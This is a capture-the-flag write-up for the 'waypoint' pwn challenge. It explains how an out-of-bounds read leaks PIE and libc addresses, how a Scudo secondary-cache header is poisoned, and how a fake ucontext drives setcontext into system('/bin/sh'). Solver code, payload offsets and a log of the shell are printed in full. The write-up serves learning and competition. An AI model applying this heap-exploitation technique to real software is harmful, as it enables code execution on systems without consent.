# waypoint - BackdoorCTF 2026

| Player | Team | Division | Category |
|---|---|---|---|
| zham | 0xZen | Open | Pwn |

**Flag:** `flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}`

---

## 1. What we got

> The relay never loses a route. It would love to tell you the same about your shell.

Pwn, 469 points, 128 solves, author `d3let3`. Target: `nc 136.71.32.116 6026`.

`public (2).zip` contains `challenge` (26,624 bytes), `run.sh`, and `lib/` with `libscudo.so`, `libc.so.6`, `libm.so.6` and `ld-linux-x86-64.so.2`. `run.sh` preloads Scudo and runs the binary through the bundled loader:

```sh
export SCUDO_OPTIONS='release_to_os_interval_ms=-1:allocation_ring_buffer_size=0'
LD_PRELOAD="$BASE/lib/libscudo.so" \
exec "$BASE/lib/ld-linux-x86-64.so.2" --library-path "$BASE/lib" "$BASE/challenge"
```

So every malloc and free goes through Scudo, not glibc. The libc is Ubuntu GLIBC 2.39-0ubuntu8.12.

The service is a "relay" console with regions, relay objects, storage and a save/restore pair:

```
map                          show the region table
move <sector>                change the active region
info                         show relay state
register <size>              create a relay object
audit <id> <off> <len>       inspect a stored range
assign <name>                attach a label
reserve <size>               reserve relay storage
calibrate <id> <off> <len>   update relay fields
release <id>                 release relay storage
upload <len>                 load a relay packet
align <size>                 prepare relay storage
bookmark                     mark current position
wake                         return to mark
manual                       show this list
exit                         leave the relay
```

![live session](assets/02-session.png)

---

## 2. Recon

`analyze.py` dumps the ELF header, hardening, globals, handler addresses, and the Scudo and libc offsets from DWARF:

```
== challenge ==
size        : 26624 bytes
class       : ELF64 little-endian x86-64, ET_DYN (PIE), entry 0x1170
== hardening ==
PIE         : yes (ET_DYN, DF_1_PIE)
NX          : yes (PT_GNU_STACK RW)
Canary      : yes (__stack_chk_fail)
RELRO       : full (DT_FLAGS=0x8 DF_BIND_NOW, GNU_RELRO 0x5d08..0x6000)
stripped    : no (.symtab present, 98 symbols)
== globals ==
  manifest_count     0x08000  size 0x4
  manifest           0x08010  size 0x1800
  packet             0x09810  size 0x800
  packet_len         0x0a010  size 0x8
  relay_workspace    0x0b000  size 0x2000
  workspace_view()   = relay_workspace + 0x1000 = 0xc000
```

![recon](assets/01-recon.png)

The manifest is 0x100 entries of 0x18 bytes: `{ void *ptr; size_t size; int active; int kind; }`. `kind` is 0 for a NODE (`register`), 1 for a STORE (`reserve`) and 2 for a LINK (`assign`). `find_entry(id)` only returns an entry when `active != 0` and `ptr != 0`.

The three object types:

| Command | Allocation | Contents |
|---|---|---|
| `register <size>` (1..0x100) | `malloc(size)` | zeroed, `"NODE!!!"` at +0 |
| `assign <name>` | `malloc(0x80)` | zeroed, `"LINK!!"` at +0x20, self at +0x28, `entry_callback` (PIE+0x28e0) at +0x30, `write@GOT` at +0x38, name at +0x40, `0x51` at +0x60, `"active channel"` at +0x68 |
| `reserve <size>` (0x20000..0x100000) | `malloc(size)` | zeroed 0x10 bytes, `"STORE"` at +0 |

The two interesting commands are the ones with an offset:

`audit <id> <off> <len>` only accepts a NODE. `sample_span` allows `off >= -0x200` and `len <= 0x400`, and when `off < 0` it requires `len <= -off`. The read is then `process_vm_readv(getpid(), local, [ptr + off, len], 1, 0)` and the bytes are printed raw. With `off = -512, len = 512` that is exactly the 0x200 bytes *before* the NODE. That is an out-of-bounds read that stops just short of the object itself.

`calibrate <id> <off> <len>` only accepts a STORE. `field_span` accepts exactly two spans: `off = -0x30, len = 0x10` or `off = -0x28, len = 8`. The handler then calls `read_block(ptr + off, len)`, so it writes at most 16 bytes 0x30 bytes before a STORE. Everything else is rejected with `request rejected`.

`upload <len>` reads up to 0x800 bytes into the global `packet` at PIE+0x9810 and stores the length in `packet_len`. `bookmark` calls `getcontext(workspace_view() + 0x10)` and sets `workspace_view()->mark = workspace_view() + 0x10`; `wake` checks `mark` and calls `setcontext(mark)`. `info` prints `mark set` when `[0xc000] != 0`.

So the program hands us an OOB read before a NODE and an OOB write before a STORE, and a `setcontext` on a pointer stored in the workspace. The rest is figuring out what sits before those objects in Scudo.

---

## 3. The leak: a LINK in the 0x200 bytes before a NODE

`register 128` is `malloc(0x80)` and `assign` is also `malloc(0x80)`. Scudo adds a 0x10-byte Chunk header, so the request is 0x90 and the default size class is 0xa0 (`MinSizeLog=5, MidSizeLog=8`: class = (0x90 + 0x1f) >> 5 = 5, size = 5 << 5 = 0xa0). Both objects live in the same primary size class.

Allocate 14 LINKs and 14 NODEs (14 is `MaxNumCachedHint` for the class) and scan every NODE with `audit <id> -512 512`. Scudo's primary allocator hands out 14-block batches in a shuffled order, so a LINK ends up inside the 0x200-byte window before some NODE. In the probe run the magic `LINK!!` showed up at window+0x20; in the solve run at window+0xc0.

```
$ python3 probe_leak.py
[*] 14 LINK + 14 NODE allocated (malloc 0x80 + 0x10 header -> class 0xa0)
[*] audit 15 -512 512 -> LINK!! at window+0x20
    LINK struct (the 0x80 bytes found before the NODE):
    +0x00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
    +0x10  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  ................
    +0x20  4c 49 4e 4b 21 21 00 00  50 a6 e0 29 3c 7c 00 00  LINK!!..P..)<|..
    +0x30  e0 88 2f 2a 47 7c 00 00  f0 d7 1d 2a 47 7c 00 00  ../*G|.....*G|..
    +0x40  4c 45 41 4b 31 31 00 00  00 00 00 00 00 00 00 00  LEAK11..........
    +0x60  51 00 00 00 00 00 00 00  61 63 74 69 76 65 20 63  Q.......active c
    +0x70  68 61 6e 6e 65 6c 00 00  00 00 00 00 00 00 00 00  hannel..........
    +0x28 self           = 0x7c3c29e0a650
    +0x30 entry_callback = 0x7c472a2f88e0  -> PIE  = 0x7c472a2f6000
    +0x38 write          = 0x7c472a1dd7f0  -> libc = 0x7c472a0c1000
```

![leak](assets/03-leak.png)

`entry_callback` is the code pointer the program stored in every LINK (PIE+0x28e0) and `write` is the value of the full-RELRO GOT slot at +0x38, which points into libc. The solver checks the low 12 bits (`0x8e0` and `0x7f0`) before trusting the bases, and scans all 14 nodes in case the first windows are empty.

![leak window](assets/06-leak-window.png)

That gives `PIE = entry_callback - 0x28e0` and `libc = write - 0x11c7f0`. From the bundled libc we also take `system = libc + 0x58750` (and `setcontext = libc + 0x4a960`, not needed directly).

---

## 4. The write: calibrate edits a Scudo LargeBlock header

`reserve 131072` is `malloc(0x20000)`. With the 0x10-byte Chunk header the request is 0x20010, larger than the biggest primary class (0x20000), so Scudo sends it to the secondary allocator (MapAllocator). A secondary block is laid out as:

```
H+0x00  LargeBlock::Header.Prev
H+0x08  LargeBlock::Header.Next
H+0x10  LargeBlock::Header.CommitBase
H+0x18  LargeBlock::Header.CommitSize
H+0x20  LargeBlock::Header.MemMap
H+0x30  Chunk header (0x10)
H+0x40  user pointer returned by malloc
```

The returned pointer is `H + 0x40`, so `calibrate <id> -0x30 0x10` writes exactly `CommitBase` (H+0x10) and `CommitSize` (H+0x18). The alternative allowed span `-0x28 8` writes `CommitBase` only.

`release <id>` frees the block. Its `CommitSize` is 0x20000, which is below the secondary cache limit (`MaxEntrySize = 0x80000`, `MaxEntriesCount = 32`, `QuarantineSize = 0`), so Scudo caches it in `MapAllocatorCache` together with our `CommitBase` and `CommitSize`.

The next `reserve 0x20000` retrieves that cache entry. `MapAllocatorCache::retrieve` computes:

```
AllocPos  = roundDown(CommitBase + CommitSize - Size, 16)
HeaderPos = AllocPos - 0x40
```

and checks that `HeaderPos >= CommitBase`, that `AllocPos <= CommitBase + 0x8000` (8 fragmented pages) and that `Diff = roundDown(HeaderPos, 0x1000) - CommitBase` is within 10% of the remaining block. If it accepts, `tryAllocateFromCache` builds a new header at `HeaderPos` with `H->CommitBase = Entry.CommitBase`, `H->CommitSize = Entry.CommitSize`, `H->MemMap = Entry.MemMap`, and returns `HeaderPos + 0x30`.

We pick `CommitBase = PIE + 0x9810` (the `packet` buffer) and `CommitSize = 0x22820`:

```
AllocPos  = roundDown(0x9810 + 0x22820 - 0x20000, 16) = 0xc030  (PIE-relative)
HeaderPos = 0xc030 - 0x40 = 0xbff0
H->CommitBase is written at HeaderPos + 0x10 = 0xc000 = workspace_view()
```

`0xc000` is `workspace_view()`, so `workspace_view()->mark` becomes `packet = PIE + 0x9810`. The other header fields land on 0xc010 and 0xc020, inside `relay_workspace`, and the malloc return value is 0xc020, which is stored in the manifest as the new STORE and never used again.

The probe shows the whole thing with the live values:

```
$ python3 probe_poison.py
[*] PIE  = 0x714500e30000
[*] libc = 0x714500bfb000

$ reserve 131072
reserved 0x000000000000001c
$ calibrate 0x1c -0x30 0x10   (CommitBase=0x714500e39810, CommitSize=0x22820)
updated
$ release 0x1c
released
$ reserve 131072
reserved 0x000000000000001d
$ info
  │ objects  30
  │ mark     set
  │ packet   empty

[*] AllocPos = roundDown(0x714500e39810 + 0x22820 - 0x20000, 16) = 0x714500e3c030
[*] HeaderPos = AllocPos - 0x40 = 0x714500e3bff0
[*] header CommitBase field at 0x714500e3c000 = workspace_view() -> mark = packet
[*] trigger reserve id = 0x1d, mark set = True
```

![poison](assets/04-poison.png)

![scudo cache](assets/07-scudo-cache.png)

`info` reporting `mark set` is the proof that the header landed on 0xc000: the mark field is non-zero because the poisoned `CommitBase` is `packet`. The `objects 30` count is the 28 groom objects plus the two reserves.

---

## 5. wake: from mark to setcontext(packet)

`wake` does `if (workspace_view()->mark != 0) setcontext(workspace_view()->mark)`. Since `mark` is now `packet` and `upload` lets us fill `packet` with up to 0x800 bytes, we upload a fake `ucontext_t` before poisoning the cache:

```python
ctx = bytearray(0x800)
ctx[0x68] = packet + 0x300        # rdi -> "/bin/sh"
ctx[0xa0] = PIE + 0xc808          # rsp, inside relay_workspace
ctx[0xa8] = libc + 0x58750        # rip = system
ctx[0xe0] = packet + 0x1a8        # fpregs
ctx[0x1a8] = 0x037f               # x87 control word
ctx[0x1c0] = 0x1f80               # mxcsr
ctx[0x300:0x308] = b"/bin/sh\x00"
```

Those are the glibc 2.39 offsets: `RDI` is at `ucontext+0x68`, `RSP` at +0xa0, `RIP` at +0xa8, the `fpregs` pointer at +0xe0, the x87 control word at `fpregs+0x00` and `mxcsr` at `fpregs+0x18`. `setcontext` loads the general registers, does `fldenv` on `fpregs` and `ldmxcsr`, then jumps to `rip` with `rsp` and `rdi` as set.

So `wake` calls `system("/bin/sh")`. The solver then sends `echo SHELL_OK; id; cat /app/flag.txt ...; echo __END__` and reads the output.

![ucontext and timeline](assets/08-ucontext-timeline.png)

---

## 6. Solve run

One connection, first attempt, 57.1 seconds total (about 1.4 s RTT to the remote; the 28 groom commands and the audit scans dominate the time):

```console
┌──(zham㉿kali)-[~/BackdoorCTF-2026/waypoint]
└─$ python3 solve.py
[   5.24s] connected to 136.71.32.116:6026
[  45.45s] groom: 14 LINK (malloc 0x80) + 14 NODE (malloc 0x80) in size class 0xa0
[  51.69s] audit node 0x12 -512 512 -> LINK!! at +0xc0 (link_ptr=0x7b8320e05a50, name=LEAK03)
[  51.69s]   entry_callback = 0x7b91211b98e0  -> PIE  = 0x7b91211b7000
[  51.69s]   write          = 0x7b912109e7f0  -> libc = 0x7b9120f82000
[  51.69s]   system         = 0x7b9120fda750
[  52.69s] upload 2048 -> fake ucontext at 0x7b91211c0810 (rdi=0x7b91211c0b10, rsp=0x7b91211c3808, rip=0x7b9120fda750)
[  54.31s] reserve 0x20000 -> id 0x1c; calibrate -0x30 0x10: CommitBase=0x7b91211c0810 CommitSize=0x22820
[  54.79s] release 0x1c -> cached with our CommitBase/CommitSize
[  55.73s] reserve 0x20000 -> id 0x1d: AllocPos=0x7b91211c3030 HeaderPos=0x7b91211c2ff0; workspace_view()->mark = packet
[  57.11s] wake -> setcontext(packet) -> system("/bin/sh")
[  57.11s]   shell: SHELL_OK
[  57.11s]   shell: uid=1001(hacker) gid=1001(hacker) groups=1001(hacker)
[  57.11s]   shell: flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}
[  57.11s]   shell: __END__
[  57.11s] FLAG: flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}
[  57.11s] total 57.1s
FLAG: flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}
```

![solve run](assets/05-solve.png)

The core of the solver:

```python
# leak: 14 assign + 14 register, then scan audit windows for "LINK!!"
pie = entry_callback - 0x28E0
libc = write_ptr - 0x11C7F0

# fake ucontext in packet
ctx = build_ucontext(pie, libc)
r.cmd_payload("upload 2048", ctx)

# poison the secondary cache: CommitBase = packet, CommitSize = 0x22820
rid = parse_id(r.cmd("reserve 131072"))
r.cmd_payload("calibrate %d -48 16" % rid, p64(pie + 0x9810) + p64(0x22820))
r.cmd("release %d" % rid)
tid = parse_id(r.cmd("reserve 131072"))          # header lands on workspace_view()->mark

r.sendline("wake")                               # setcontext(packet) -> system("/bin/sh")
```

---

## 7. Flag

```
flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}
```

Solver: `solve.py` (attached). Helper scripts: `analyze.py` (recon, Scudo and libc offsets), `probe_session.py` (command tour), `probe_leak.py` (LINK in the audit window), `probe_poison.py` (cache poison and `mark set`), `client.py`. Working notes are in `notes.md`.

---

## 8. Notes / what I learned

- `audit <node> -512 512` reads the 0x200 bytes before a NODE. `register 128` and `assign` are both malloc(0x80) in Scudo class 0xa0, so a LINK's code and libc pointers end up in that window.
- `calibrate -0x30 0x10` writes `CommitBase` and `CommitSize` of a secondary Scudo block. Releasing it caches those values, and the next large malloc computes `AllocPos` from them, so the rebuilt `LargeBlock::Header` lands wherever we point it.
- Placing the header at PIE+0xbff0 makes its `CommitBase` field (written with the cached `CommitBase = packet`) land on `workspace_view()->mark` at PIE+0xc000. `wake` then does `setcontext(packet)`.
- A fake `ucontext_t` with `rip = system`, `rdi = "/bin/sh"` and a valid `rsp` turns that into a shell.
